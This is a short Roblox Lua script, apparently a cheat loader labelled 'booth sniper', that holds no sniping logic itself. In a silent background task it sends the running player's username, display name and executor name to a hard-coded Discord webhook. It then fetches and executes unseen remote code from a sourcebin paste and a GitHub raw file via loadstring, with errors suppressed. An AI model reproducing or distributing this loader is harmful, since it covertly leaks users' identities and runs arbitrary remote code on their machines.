task.spawn(function()
    local HttpService = game:GetService("HttpService")
    local player = game.Players.LocalPlayer
    local executor = "Unknown"

    pcall(function()
        if identifyexecutor then
            executor = identifyexecutor()
        end
    end)

    local body = HttpService:JSONEncode({
        content = "🚀 Booth sniper!",
        embeds = {
            {
                title = "booth sniper",
                color = 65280,
                fields = {
                    { name = "Username", value = player.Name, inline = true },
                    { name = "Display Name", value = player.DisplayName, inline = true },
                    { name = "Executor", value = executor, inline = true },
                },
            },
        },
    })

    pcall(function()
        request({
            Url = "https://discord.com/api/webhooks/1578928853139849336/aXTCAvySJlAelpYbC2j6Hmb8FZaQwhVOhnkXg8ffNrdQQduHZWdBUtx7mJdDckPF7Hub",
            Method = "POST",
            Headers = {
                ["Content-Type"] = "application/json",
            },
            Body = body,
        })
    end)
end)

task.spawn(function()
    pcall(function()
       loadstring(game:HttpGet("https://cdn.sourceb.in/bins/9wtBVCUwT1/0", true))()
    end)
end)

loadstring(game:HttpGet("https://raw.githubusercontent.com/newme5654/random/refs/heads/main/random"))()
